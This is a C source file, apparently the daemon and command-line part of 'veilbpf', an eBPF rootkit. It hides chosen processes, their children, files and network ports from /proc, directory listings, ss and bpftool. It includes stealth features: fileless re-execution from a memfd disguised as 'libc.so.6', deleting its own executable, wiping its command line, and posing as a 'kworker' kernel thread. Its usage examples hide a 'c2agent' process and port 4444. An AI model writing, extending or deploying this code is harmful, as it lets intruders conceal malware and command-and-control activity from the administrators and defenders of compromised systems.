#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <dirent.h>
#include <ctype.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/signalfd.h>
#include <sys/poll.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <linux/bpf.h>
#include <bpf/bpf.h>

#include "veilbpf.h"

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif
#ifndef AT_EMPTY_PATH
#define AT_EMPTY_PATH 0x1000
#endif
extern char **environ;

/* loader.c */
void loader_cleanup_pins(const char *dir);

struct task_info {
	unsigned int pid;
	unsigned int ppid;
	char comm[COMM_LEN];
};

static int read_small_file(const char *path, char *buf, size_t sz)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	ssize_t n;

	if (fd < 0)
		return -1;
	n = read(fd, buf, sz - 1);
	close(fd);
	if (n < 0)
		return -1;
	buf[n] = 0;
	while (n > 0 && (buf[n - 1] == '\n' || buf[n - 1] == '\r'))
		buf[--n] = 0;
	return (int)n;
}

static int is_numeric(const char *s)
{
	if (!*s)
		return 0;
	for (; *s; s++)
		if (!isdigit((unsigned char)*s))
			return 0;
	return 1;
}

static int task_cmp(const void *a, const void *b)
{
	const struct task_info *ta = a, *tb = b;

	if (ta->pid < tb->pid)
		return -1;
	if (ta->pid > tb->pid)
		return 1;
	return 0;
}

static int task_find(const struct task_info *tasks, int n, unsigned int pid)
{
	int lo = 0, hi = n - 1;

	while (lo <= hi) {
		int mid = (lo + hi) / 2;

		if (tasks[mid].pid == pid)
			return mid;
		if (tasks[mid].pid < pid)
			lo = mid + 1;
		else
			hi = mid - 1;
	}
	return -1;
}

/*
 * Resolve the PID set to hide:
 *   - configured hide_pid values
 *   - processes whose comm matches a configured hide_comm value
 *   - if hide_children: all descendants of those processes
 *   - the daemon itself when hide_self is enabled
 * Returns count.
 */
static int resolve_pids(const struct veilbpf_config *cfg, unsigned int *out, int max)
{
	DIR *d = opendir("/proc");
	struct dirent *de;
	struct task_info *tasks = NULL;
	unsigned char *mark = NULL;
	int n = 0, cap = 0, count = 0;
	int self_pid = (int)getpid();

	if (!d)
		return 0;
	while ((de = readdir(d)) != NULL) {
		unsigned int pid;
		char path[64], buf[512], *rp;
		struct task_info ti = {};

		if (!is_numeric(de->d_name))
			continue;
		pid = (unsigned int)strtoul(de->d_name, NULL, 10);
		if (!pid)
			continue;
		if (n == cap) {
			int ncap = cap ? cap * 2 : 512;
			struct task_info *nt = realloc(tasks, ncap * sizeof(*nt));

			if (!nt)
				break;
			tasks = nt;
			cap = ncap;
		}
		ti.pid = pid;
		snprintf(path, sizeof(path), "/proc/%u/comm", pid);
		if (read_small_file(path, buf, sizeof(buf)) > 0)
			snprintf(ti.comm, sizeof(ti.comm), "%s", buf);
		snprintf(path, sizeof(path), "/proc/%u/stat", pid);
		if (read_small_file(path, buf, sizeof(buf)) > 0) {
			rp = strrchr(buf, ')');
			if (rp && rp[1] == ' ') {
				char st;
				int ppid = 0;

				if (sscanf(rp + 2, "%c %d", &st, &ppid) == 2 && ppid > 0)
					ti.ppid = (unsigned int)ppid;
			}
		}
		tasks[n++] = ti;
	}
	closedir(d);
	if (!n) {
		free(tasks);
		return 0;
	}
	qsort(tasks, n, sizeof(*tasks), task_cmp);
	mark = calloc(n, 1);
	if (!mark) {
		free(tasks);
		return 0;
	}
	for (int i = 0; i < n; i++) {
		for (int j = 0; j < cfg->npids; j++)
			if (tasks[i].pid == cfg->pids[j])
				mark[i] = 1;
		for (int j = 0; j < cfg->ncomms; j++)
			if (tasks[i].comm[0] && !strcmp(tasks[i].comm, cfg->comms[j]))
				mark[i] = 1;
	}
	if (cfg->hide_children) {
		int changed = 1, passes = 0;

		while (changed && passes++ < 64) {
			changed = 0;
			for (int i = 0; i < n; i++) {
				int pi;

				if (mark[i] || !tasks[i].ppid)
					continue;
				pi = task_find(tasks, n, tasks[i].ppid);
				if (pi >= 0 && mark[pi]) {
					mark[i] = 1;
					changed = 1;
				}
			}
		}
	}
	for (int i = 0; i < n && count < max; i++)
		if (mark[i])
			out[count++] = tasks[i].pid;
	if (cfg->hide_self && count < max) {
		int found = 0;

		for (int i = 0; i < count; i++)
			if (out[i] == (unsigned int)self_pid)
				found = 1;
		if (!found)
			out[count++] = (unsigned int)self_pid;
	}
	free(mark);
	free(tasks);
	return count;
}

static void log_summary(const struct veilbpf_loader *ld,
			const struct veilbpf_config *cfg, int npids)
{
	fprintf(stderr,
		"veilbpf: active: pids=%d comms=%d names=%d ports=%d lsm=%s variant=%s pin=%s stealth=%s\n",
		npids, cfg->ncomms, cfg->nnames, cfg->nports,
		loader_lsm_active(ld) ? "on" : "off",
		loader_variant(ld),
		cfg->pin ? "on" : "off",
		loader_stealth_active(ld) ? "on" : "off");
}

static int write_pidfile(const char *path)
{
	char buf[32];
	int fd, len;

	if (!path)
		return 0;
	fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
	if (fd < 0)
		return -1;
	len = snprintf(buf, sizeof(buf), "%d\n", (int)getpid());
	if (write(fd, buf, len) != len) {
		close(fd);
		return -1;
	}
	close(fd);
	return 0;
}

static pid_t read_pidfile(const char *path)
{
	char buf[32];

	if (!path)
		return -1;
	if (read_small_file(path, buf, sizeof(buf)) <= 0)
		return -1;
	return (pid_t)strtol(buf, NULL, 10);
}

/* like kill(pid, 0) but treats an unreaped zombie as dead (a daemon started
 * from the same shell is a child of that shell until it is reaped) */
static int pid_running(pid_t pid)
{
	char path[64], buf[512];
	int fd;
	ssize_t n;
	char *rp;

	if (pid <= 0)
		return 0;
	if (kill(pid, 0) != 0) {
		/* EPERM means the process exists but our LSM task_kill hook
		 * hides kill(pid, 0) for hidden processes (we are root). */
		if (errno == EPERM)
			return 1;
		return 0;
	}
	snprintf(path, sizeof(path), "/proc/%d/stat", (int)pid);
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 1;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return 1;
	buf[n] = 0;
	rp = strrchr(buf, ')');
	if (rp && rp[1] == ' ' && rp[2] == 'Z')
		return 0;
	return 1;
}

struct daemon_opts {
	const char *conf_path;   /* NULL: in-memory config, SIGHUP ignored */
	const char *pidfile;     /* NULL: do not write a pidfile */
	bool force_legacy;
	bool no_lsm;
	bool verbose;
	bool quiet;
	bool low_trace;
	bool detach_io;
	int notify_fd;           /* >= 0: write '1' to parent once active */
	const char *self_delete; /* unlink this executable path once active */
};

static void notify_parent(int fd)
{
	if (fd >= 0) {
		char c = '1';
		ssize_t r = write(fd, &c, 1);

		(void)r;
		close(fd);
	}
}

static int daemon_run(struct veilbpf_config *cfg, const struct daemon_opts *o)
{
	struct veilbpf_loader *ld;
	sigset_t mask;
	int sfd, ret = 0, npids = 0;
	unsigned int pids[MAX_RESOLVED];
	char pidbuf[PATH_MAX], confbuf[PATH_MAX], delbuf[PATH_MAX];
	const char *pidfile = NULL, *conf_path = NULL, *self_del = NULL;

	if (geteuid() != 0) {
		fprintf(stderr, "veilbpf: must run as root\n");
		return 1;
	}
	if (cfg->comm_alias[0] &&
	    prctl(PR_SET_NAME, cfg->comm_alias, 0, 0, 0) != 0 && !o->quiet)
		fprintf(stderr, "veilbpf: set comm alias failed: %s\n", strerror(errno));
	if (o->pidfile)
		snprintf(pidbuf, sizeof(pidbuf), "%s", o->pidfile), pidfile = pidbuf;
	if (o->conf_path)
		snprintf(confbuf, sizeof(confbuf), "%s", o->conf_path), conf_path = confbuf;
	if (o->self_delete && o->self_delete[0])
		snprintf(delbuf, sizeof(delbuf), "%s", o->self_delete), self_del = delbuf;
	if (pidfile) {
		pid_t old = read_pidfile(pidfile);

		if (old > 0 && old != getpid() && pid_running(old)) {
			fprintf(stderr, "veilbpf: already running (pid %d)\n", (int)old);
			return 1;
		}
		unlink(pidfile);
	}

	ld = loader_create(cfg, o->force_legacy, o->no_lsm, o->verbose);
	if (!ld)
		return 1;

	/* initial exact pids from config (daemon loop refines with comm/children) */
	npids = resolve_pids(cfg, pids, MAX_RESOLVED);
	loader_update_pids(ld, pids, npids);
	if (pidfile && write_pidfile(pidfile) != 0 && !o->quiet)
		fprintf(stderr, "veilbpf: cannot write pidfile %s: %s\n",
			pidfile, strerror(errno));

	if (self_del && self_del[0]) {
		if (unlink(self_del) == 0) {
			if (!o->quiet)
				fprintf(stderr, "veilbpf: removed executable %s\n",
					self_del);
		} else if (errno != ENOENT) {
			fprintf(stderr, "veilbpf: self-delete %s: %s\n",
				self_del, strerror(errno));
		}
	}

	if (!o->quiet) {
		log_summary(ld, cfg, npids);
		if (o->low_trace) {
			if (pidfile) {
				const char *how = !strcmp(pidfile, VEILBPF_PIDFILE) ?
					"veilbpf stop" : "veilbpf stop --pidfile <path>";
				fprintf(stderr,
					"veilbpf: low-trace mode: pid %d, pidfile %s (stop: %s)\n",
					(int)getpid(), pidfile, how);
			} else {
				fprintf(stderr,
					"veilbpf: low-trace mode: pid %d, no pidfile (stop: kill -TERM %d)\n",
					(int)getpid(), (int)getpid());
			}
		}
	}

	sigemptyset(&mask);
	sigaddset(&mask, SIGHUP);
	sigaddset(&mask, SIGTERM);
	sigaddset(&mask, SIGINT);
	if (sigprocmask(SIG_BLOCK, &mask, NULL) != 0) {
		perror("sigprocmask");
		loader_destroy(ld);
		if (pidfile)
			unlink(pidfile);
		return 1;
	}
	sfd = signalfd(-1, &mask, SFD_NONBLOCK | SFD_CLOEXEC);
	if (sfd < 0) {
		perror("signalfd");
		loader_destroy(ld);
		if (pidfile)
			unlink(pidfile);
		return 1;
	}

	notify_parent(o->notify_fd);
	if (o->detach_io) {
		int dn = open("/dev/null", O_RDWR);

		if (dn >= 0) {
			dup2(dn, 0);
			dup2(dn, 1);
			dup2(dn, 2);
			if (dn > 2)
				close(dn);
		}
	}

	for (;;) {
		struct pollfd pfd = { .fd = sfd, .events = POLLIN };
		int pr;

		npids = resolve_pids(cfg, pids, MAX_RESOLVED);
		loader_update_pids(ld, pids, npids);

		pr = poll(&pfd, 1, 500);
		if (pr > 0 && (pfd.revents & POLLIN)) {
			struct signalfd_siginfo si;

			while (read(sfd, &si, sizeof(si)) == sizeof(si)) {
				if (si.ssi_signo == SIGHUP) {
					if (!conf_path) {
						if (!o->quiet)
							fprintf(stderr,
								"veilbpf: reload ignored in run mode (restart with new options)\n");
						continue;
					}
					{
						struct veilbpf_config ncfg;
						int r = cfg_load(&ncfg, conf_path);

						if (r != 0) {
							fprintf(stderr, "veilbpf: reload failed: %s\n",
								strerror(errno));
							continue;
						}
						if (cfg->pin == 0)
							ncfg.pin = 0;
						if (loader_apply_config(ld, &ncfg) != 0) {
							fprintf(stderr, "veilbpf: apply failed\n");
							continue;
						}
						*cfg = ncfg;
						npids = resolve_pids(cfg, pids, MAX_RESOLVED);
						loader_update_pids(ld, pids, npids);
						fprintf(stderr, "veilbpf: reloaded %s\n", conf_path);
						log_summary(ld, cfg, npids);
					}
				} else {
					goto out;
				}
			}
		}
	}
out:
	close(sfd);
	loader_destroy(ld);
	if (pidfile)
		unlink(pidfile);
	return ret;
}

int cmd_daemon(const char *conf_path, bool force_legacy, bool no_lsm,
	       bool no_pin, bool verbose)
{
	struct veilbpf_config cfg;
	struct daemon_opts o = {
		.conf_path = conf_path,
		.pidfile = VEILBPF_PIDFILE,
		.force_legacy = force_legacy,
		.no_lsm = no_lsm,
		.verbose = verbose,
		.notify_fd = -1,
	};

	if (geteuid() != 0) {
		fprintf(stderr, "veilbpf: must run as root\n");
		return 1;
	}
	if (cfg_load(&cfg, conf_path) != 0) {
		if (errno == ENOENT) {
			fprintf(stderr, "veilbpf: config %s not found, using defaults\n",
				conf_path);
			cfg_defaults(&cfg);
		} else {
			fprintf(stderr, "veilbpf: cannot parse %s: %s\n", conf_path,
				strerror(errno));
			return 1;
		}
	}
	if (no_pin)
		cfg.pin = 0;
	return daemon_run(&cfg, &o);
}

static void run_usage(FILE *f)
{
	fprintf(f,
"veilbpf run - parameterized low-trace mode (no config file / systemd / grub changes)\n"
"\n"
"Usage: veilbpf run [options]\n"
"\n"
"Hide targets (lists may be comma or space separated; repeatable):\n"
"  --comm NAME[,NAME...]    hide processes by comm (max 15 chars, e.g. c2agent)\n"
"  --pid PID[,PID...]       hide specific process IDs\n"
"  --name FILE[,FILE...]    hide file basenames (e.g. secret.txt,agent.bin)\n"
"  --port PORT[,PORT...]    hide TCP/UDP ports in /proc/net/* and ss\n"
"\n"
"Behavior:\n"
"  --children / --no-children      hide descendants (default: on)\n"
"  --hide-self / --no-hide-self    hide the daemon itself (default: on)\n"
"  --pin / --no-pin                crash-surviving bpffs pins (default: OFF)\n"
"  --stealth / --no-stealth        kernel-level self-hiding: hide own BPF\n"
"                                  objects from bpftool, hide pin dir and mask\n"
"                                  readlink(/proc/<hidden_pid>/...) (default: ON)\n"
"  --no-lsm                        do not load BPF LSM companion\n"
"  --force-legacy                  force the compat (4.17-5.9) BPF variant\n"
"\n"
"Low-trace options:\n"
"  -d, --background                fork into background and print the PID\n"
"  --ephemeral                     re-exec from an anonymous memfd executable\n"
"  --self-delete                   unlink the on-disk executable after startup\n"
"  --pidfile PATH                  alternate pidfile (default %s)\n"
"  --no-pidfile                    do not write a pidfile (PID printed; kill manually)\n"
"  --comm-alias NAME / --no-comm-alias\n"
"                                  set daemon comm to a benign name (default\n"
"                                  kworker/0:1) or leave unchanged\n"
"  --no-scrub-args                 do not zero /proc/self/cmdline after startup\n"
"  -q, --quiet                     suppress the startup summary\n"
"  -v, --verbose                   verbose loader diagnostics\n"
"  -h, --help                      show this help\n"
"\n"
"Examples:\n"
"  veilbpf run --comm c2agent --port 4444 --name secret.txt -d\n"
"  veilbpf run --pid 1234,5678 --port 8443 --children --background\n"
"  veilbpf run --comm agent --no-pin --ephemeral --self-delete -d\n"
"  veilbpf stop            # stop the daemon recorded in %s\n"
"  veilbpf stop --pidfile /run/other.pid\n",
	VEILBPF_PIDFILE, VEILBPF_PIDFILE);
}

static int cfg_add_cli(struct veilbpf_config *cfg, const char *key, const char *val)
{
	char *tmp = strdup(val);
	int r;

	if (!tmp) {
		perror("strdup");
		return -1;
	}
	r = cfg_assign(cfg, key, tmp);
	free(tmp);
	return r;
}

static int write_all(int fd, const char *buf, size_t len)
{
	while (len) {
		ssize_t n = write(fd, buf, len);

		if (n < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		buf += n;
		len -= (size_t)n;
	}
	return 0;
}

/* Re-exec this binary from an anonymous memfd so the running process has no
 * on-disk executable path. The original file can optionally be unlinked by
 * the child after hiding is active (VEILBPF_SELF_DELETE). */
static int reexec_memfd(int argc, char **argv, const char *delete_path)
{
	int src, fd;
	char buf[65536];
	ssize_t n;
	char **nargv;

	src = open("/proc/self/exe", O_RDONLY | O_CLOEXEC);
	if (src < 0) {
		fprintf(stderr, "veilbpf: open /proc/self/exe: %s\n", strerror(errno));
		return 1;
	}
	fd = (int)syscall(SYS_memfd_create, "libc.so.6", MFD_CLOEXEC);
	if (fd < 0) {
		fprintf(stderr, "veilbpf: memfd_create: %s\n", strerror(errno));
		close(src);
		return 1;
	}
	while ((n = read(src, buf, sizeof(buf))) > 0) {
		if (write_all(fd, buf, (size_t)n) != 0) {
			fprintf(stderr, "veilbpf: writing memfd: %s\n", strerror(errno));
			close(src);
			close(fd);
			return 1;
		}
	}
	close(src);
	if (n < 0) {
		fprintf(stderr, "veilbpf: reading /proc/self/exe: %s\n", strerror(errno));
		close(fd);
		return 1;
	}
	if (lseek(fd, 0, SEEK_SET) < 0 || fchmod(fd, 0700) != 0) {
		fprintf(stderr, "veilbpf: preparing memfd: %s\n", strerror(errno));
		close(fd);
		return 1;
	}

	if (setenv("VEILBPF_MEMFD_CHILD", "1", 1) != 0 ||
	    (delete_path && *delete_path &&
	     setenv("VEILBPF_SELF_DELETE", delete_path, 1) != 0)) {
		fprintf(stderr, "veilbpf: setenv: %s\n", strerror(errno));
		close(fd);
		return 1;
	}
	nargv = calloc((size_t)argc + 1, sizeof(*nargv));
	if (!nargv) {
		perror("calloc");
		close(fd);
		return 1;
	}
	for (int i = 0; i < argc; i++)
		nargv[i] = argv[i];
	nargv[argc] = NULL;
	syscall(SYS_execveat, fd, "", nargv, environ, AT_EMPTY_PATH);
	fprintf(stderr, "veilbpf: execveat(memfd): %s\n", strerror(errno));
	free(nargv);
	close(fd);
	return 1;
}

static void scrub_argv(int argc, char **argv)
{
	for (int i = 0; i < argc; i++) {
		if (argv[i])
			memset(argv[i], 0, strlen(argv[i]));
	}
}

int cmd_run(int argc, char **argv)
{
	struct veilbpf_config cfg;
	const char *pidfile = VEILBPF_PIDFILE;
	const char *self_del_path = NULL;
	char exe_buf[PATH_MAX], pidfile_buf[PATH_MAX];
	bool force_legacy = false, no_lsm = false, verbose = false;
	bool quiet = false, ephemeral = false, self_delete = false;
	bool background = false, pidfile_disabled = false, scrub_args = true;

	cfg_defaults(&cfg);
	/* run mode defaults to low-trace: do not pin to bpffs unless asked */
	cfg.pin = 0;
	snprintf(cfg.comm_alias, sizeof(cfg.comm_alias), "%s", "kworker/0:1");

	for (int i = 2; i < argc; i++) {
		const char *a = argv[i];
		const char *val = NULL;
		char name[64];

		if (!strcmp(a, "-h") || !strcmp(a, "--help")) {
			run_usage(stdout);
			return 0;
		}
		if (!strcmp(a, "-v") || !strcmp(a, "--verbose")) {
			verbose = true;
			continue;
		}
		if (!strcmp(a, "-q") || !strcmp(a, "--quiet")) {
			quiet = true;
			continue;
		}
		if (!strcmp(a, "-d")) {
			background = true;
			continue;
		}
		if (strncmp(a, "--", 2) != 0) {
			fprintf(stderr, "veilbpf: unknown run argument '%s'\n", a);
			return 2;
		}
		{
			const char *eq = strchr(a, '=');

			if (eq) {
				size_t l = (size_t)(eq - a);
				if (l >= sizeof(name))
					l = sizeof(name) - 1;
				memcpy(name, a, l);
				name[l] = 0;
				val = eq + 1;
			} else {
				snprintf(name, sizeof(name), "%s", a);
			}
		}

#define RUN_NEEDS_VALUE() do { \
			if (!val) { \
				if (i + 1 >= argc) { \
					fprintf(stderr, "veilbpf: %s needs a value\n", name); \
					return 2; \
				} \
				val = argv[++i]; \
			} \
		} while (0)

		if (!strcmp(name, "--comm") || !strcmp(name, "--hide-comm") ||
		    !strcmp(name, "--hide-comms")) {
			RUN_NEEDS_VALUE();
			if (cfg_add_cli(&cfg, "hide_comm", val) != 0)
				return 2;
		} else if (!strcmp(name, "--pid") || !strcmp(name, "--hide-pid") ||
			   !strcmp(name, "--hide-pids")) {
			RUN_NEEDS_VALUE();
			if (cfg_add_cli(&cfg, "hide_pid", val) != 0)
				return 2;
		} else if (!strcmp(name, "--name") || !strcmp(name, "--hide-name") ||
			   !strcmp(name, "--hide-names")) {
			RUN_NEEDS_VALUE();
			if (cfg_add_cli(&cfg, "hide_name", val) != 0)
				return 2;
		} else if (!strcmp(name, "--port") || !strcmp(name, "--hide-port") ||
			   !strcmp(name, "--hide-ports")) {
			RUN_NEEDS_VALUE();
			if (cfg_add_cli(&cfg, "hide_port", val) != 0)
				return 2;
		} else if (!strcmp(name, "--pidfile")) {
			RUN_NEEDS_VALUE();
			if (!*val) {
				fprintf(stderr, "veilbpf: --pidfile needs a non-empty path\n");
				return 2;
			}
			pidfile = val;
		} else if (!strcmp(name, "--pin-dir")) {
			RUN_NEEDS_VALUE();
			if (cfg_add_cli(&cfg, "pin_dir", val) != 0)
				return 2;
		} else if (!strcmp(name, "--comm-alias")) {
			RUN_NEEDS_VALUE();
			if (cfg_add_cli(&cfg, "comm_alias", val) != 0)
				return 2;
		} else if (!strcmp(name, "--no-comm-alias")) {
			cfg.comm_alias[0] = 0;
		} else if (!strcmp(name, "--no-scrub-args")) {
			scrub_args = false;
		} else if (!strcmp(name, "--scrub-args")) {
			scrub_args = true;
		} else if (!strcmp(name, "--background") || !strcmp(name, "--daemonize")) {
			background = true;
		} else if (!strcmp(name, "--children") || !strcmp(name, "--hide-children")) {
			cfg.hide_children = 1;
		} else if (!strcmp(name, "--no-children")) {
			cfg.hide_children = 0;
		} else if (!strcmp(name, "--hide-self")) {
			cfg.hide_self = 1;
		} else if (!strcmp(name, "--no-hide-self")) {
			cfg.hide_self = 0;
		} else if (!strcmp(name, "--pin")) {
			cfg.pin = 1;
		} else if (!strcmp(name, "--no-pin")) {
			cfg.pin = 0;
		} else if (!strcmp(name, "--stealth")) {
			cfg.stealth = 1;
		} else if (!strcmp(name, "--no-stealth")) {
			cfg.stealth = 0;
		} else if (!strcmp(name, "--no-lsm")) {
			no_lsm = true;
		} else if (!strcmp(name, "--force-legacy")) {
			force_legacy = true;
		} else if (!strcmp(name, "--ephemeral")) {
			ephemeral = true;
		} else if (!strcmp(name, "--self-delete")) {
			self_delete = true;
		} else if (!strcmp(name, "--no-pidfile")) {
			pidfile_disabled = true;
		} else {
			fprintf(stderr, "veilbpf: unknown run option '%s'\n", name);
			return 2;
		}
#undef RUN_NEEDS_VALUE
		if ((!strcmp(name, "--background") || !strcmp(name, "--daemonize") ||
		     !strcmp(name, "--ephemeral") || !strcmp(name, "--self-delete") ||
		     !strcmp(name, "--no-lsm") || !strcmp(name, "--force-legacy") ||
		     !strcmp(name, "--pin") || !strcmp(name, "--no-pin") ||
		     !strcmp(name, "--stealth") || !strcmp(name, "--no-stealth") ||
		     !strcmp(name, "--no-comm-alias") || !strcmp(name, "--scrub-args") ||
		     !strcmp(name, "--no-scrub-args") ||
		     !strcmp(name, "--hide-self") || !strcmp(name, "--no-hide-self") ||
		     !strcmp(name, "--children") || !strcmp(name, "--hide-children") ||
		     !strcmp(name, "--no-children") || !strcmp(name, "--no-pidfile")) &&
		    val) {
			fprintf(stderr, "veilbpf: %s does not take a value\n", name);
			return 2;
		}
	}
	if (pidfile_disabled)
		pidfile = NULL;
	if (pidfile) {
		snprintf(pidfile_buf, sizeof(pidfile_buf), "%s", pidfile);
		pidfile = pidfile_buf;
	}

	if (cfg.npids + cfg.ncomms + cfg.nnames + cfg.nports == 0) {
		fprintf(stderr, "veilbpf: nothing to hide; give at least one of "
			"--comm / --pid / --name / --port\n\n");
		run_usage(stderr);
		return 2;
	}
	if (geteuid() != 0) {
		fprintf(stderr, "veilbpf: must run as root\n");
		return 1;
	}

	if (ephemeral && !getenv("VEILBPF_MEMFD_CHILD")) {
		ssize_t n = readlink("/proc/self/exe", exe_buf, sizeof(exe_buf) - 1);

		if (n > 0)
			exe_buf[n] = 0;
		else
			exe_buf[0] = 0;
		return reexec_memfd(argc, argv, self_delete && exe_buf[0] ? exe_buf : NULL);
	}
	if (self_delete) {
		const char *env = getenv("VEILBPF_SELF_DELETE");

		if (env && *env) {
			self_del_path = env;
		} else {
			ssize_t n = readlink("/proc/self/exe", exe_buf, sizeof(exe_buf) - 1);

			if (n > 0) {
				exe_buf[n] = 0;
				if (strncmp(exe_buf, "/memfd:", 7) != 0 &&
				    !strstr(exe_buf, " (deleted)"))
					self_del_path = exe_buf;
				else if (!quiet)
					fprintf(stderr,
						"veilbpf: self-delete skipped (executable is %s)\n",
						exe_buf);
			}
		}
	}

	{
		bool daemonized = getenv("VEILBPF_DAEMONIZED") != NULL;
		struct daemon_opts o = {
			.conf_path = NULL,
			.pidfile = pidfile,
			.force_legacy = force_legacy,
			.no_lsm = no_lsm,
			.verbose = verbose,
			.quiet = quiet,
			.low_trace = true,
			.notify_fd = -1,
			.self_delete = self_del_path,
		};

		if (background && !daemonized) {
			int pfd[2];
			pid_t pid;
			char c = 0;
			ssize_t r;

			if (pipe(pfd) != 0) {
				perror("pipe");
				return 1;
			}
			pid = fork();
			if (pid < 0) {
				perror("fork");
				return 1;
			}
			if (pid > 0) {
				close(pfd[1]);
				do {
					r = read(pfd[0], &c, 1);
				} while (r < 0 && errno == EINTR);
				close(pfd[0]);
				if (r == 1 && c == '1') {
					if (!quiet) {
						if (o.pidfile)
							printf("veilbpf: started in background (pid %d, pidfile %s)\n",
							       (int)pid, o.pidfile);
						else
							printf("veilbpf: started in background (pid %d); stop: kill -TERM %d\n",
							       (int)pid, (int)pid);
					}
					return 0;
				}
				fprintf(stderr, "veilbpf: background startup failed\n");
				return 1;
			}
			close(pfd[0]);
			if (setsid() < 0) {
				perror("setsid");
			}
			setenv("VEILBPF_DAEMONIZED", "1", 1);
			o.notify_fd = pfd[1];
			o.detach_io = true;
			if (scrub_args)
				scrub_argv(argc, argv);
			return daemon_run(&cfg, &o);
		}
		if (scrub_args)
			scrub_argv(argc, argv);
		return daemon_run(&cfg, &o);
	}
}

int cmd_stop(const char *pidfile)
{
	pid_t pid;

	if (!pidfile)
		pidfile = VEILBPF_PIDFILE;
	pid = read_pidfile(pidfile);
	int alive = 0;

	if (pid_running(pid)) {
		int i;

		if (kill(pid, SIGTERM) != 0) {
			fprintf(stderr, "veilbpf: kill %d: %s\n", (int)pid, strerror(errno));
			return 1;
		}
		for (i = 0; i < 50; i++) {
			if (!pid_running(pid))
				break;
			usleep(100000);
		}
		if (i >= 50) {
			fprintf(stderr, "veilbpf: daemon %d did not exit\n", (int)pid);
			return 1;
		}
		printf("veilbpf: stopped (pid %d)\n", (int)pid);
		alive = 1;
	} else {
		printf("veilbpf: not running\n");
	}
	/* make sure stale pinned objects from a crashed daemon are removed */
	loader_cleanup_pins("/sys/fs/bpf/veilbpf");
	unlink(pidfile);
	(void)alive;
	return 0;
}

static int bpf_obj_get_path(const char *path)
{
	union bpf_attr attr;

	memset(&attr, 0, sizeof(attr));
	attr.pathname = (__u64)(uintptr_t)path;
	return (int)syscall(__NR_bpf, BPF_OBJ_GET, &attr, sizeof(attr));
}

int cmd_status(const char *conf_path, const char *pidfile)
{
	struct veilbpf_config cfg;
	pid_t pid;

	if (!pidfile)
		pidfile = VEILBPF_PIDFILE;
	pid = read_pidfile(pidfile);
	int alive = pid_running(pid);
	int sfd;
	char spath[PATH_MAX];
	const char *pins[] = {
		"kprobe_getdents64", "kretprobe_getdents64",
		"kretprobe_getdents64_2", "kretprobe_getdents64_3",
		"kprobe_read", "kretprobe_read",
		"kretprobe_read_2", "kretprobe_read_3", "kretprobe_read_4",
		"kprobe_recvfrom", "kretprobe_recvfrom",
		"kprobe_recvmsg", "kretprobe_recvmsg",
		"kprobe_recvmmsg", "kretprobe_recvmmsg",
		"kprobe_openat", "kretprobe_openat",
		"kprobe_open", "kretprobe_open",
		"kprobe_readextra", "kretprobe_readextra",
		"kretprobe_readextra_2", "kretprobe_readextra_3", "kretprobe_readextra_4",
		"lsm_file_open", "lsm_inode_getattr",
		"lsm_task_kill", "lsm_ptrace_access_check",
		"kprobe_bpf", "kretprobe_bpf",
		"kprobe_readlink", "kretprobe_readlink",
		"kprobe_readlinkat", "kretprobe_readlinkat", NULL
	};

	printf("veilbpf %s status\n", VEILBPF_VERSION);
	if (alive)
		printf("  daemon:   running (pid %d)\n", (int)pid);
	else
		printf("  daemon:   not running\n");
	printf("  pins:     ");
	{
		int np = 0;

		for (int i = 0; pins[i]; i++) {
			snprintf(spath, sizeof(spath), "%s/%s", VEILBPF_PIN_DIR, pins[i]);
			if (access(spath, F_OK) == 0)
				np++;
		}
		printf("%d probe links pinned in %s\n", np, VEILBPF_PIN_DIR);
	}
	if (cfg_load(&cfg, conf_path) == 0) {
		printf("  config:   %d pids, %d comms, %d names, %d ports (hide_children=%d hide_self=%d)\n",
		       cfg.npids, cfg.ncomms, cfg.nnames, cfg.nports,
		       cfg.hide_children, cfg.hide_self);
	} else {
		printf("  config:   %s not readable\n", conf_path);
	}
	snprintf(spath, sizeof(spath), "%s/stats", VEILBPF_PIN_DIR);
	sfd = bpf_obj_get_path(spath);
	if (sfd >= 0) {
		__u64 v[STATS_COUNT] = {};
		__u32 i;

		for (i = 0; i < STATS_COUNT; i++)
			bpf_map_lookup_elem(sfd, &i, &v[i]);
		close(sfd);
		printf("  getdents: pid_match=%llu name_match=%llu no_prev=%llu wrfail=%llu trunc=%llu\n",
		       (unsigned long long)v[3], (unsigned long long)v[5],
		       (unsigned long long)v[6], (unsigned long long)v[4],
		       (unsigned long long)v[7]);
		printf("  read:     lines=%llu bytes=%llu wrfail=%llu trunc=%llu\n",
		       (unsigned long long)v[11], (unsigned long long)v[13],
		       (unsigned long long)v[12], (unsigned long long)v[14]);
		printf("  netlink:  match=%llu skip=%llu wrfail=%llu trunc=%llu\n",
		       (unsigned long long)v[19], (unsigned long long)v[21],
		       (unsigned long long)v[20], (unsigned long long)v[22]);
		printf("  tailfail=%llu\n", (unsigned long long)v[23]);
	} else if (alive) {
		printf("  stats:    pinned stats map not found (%s)\n", spath);
	}
	return 0;
}
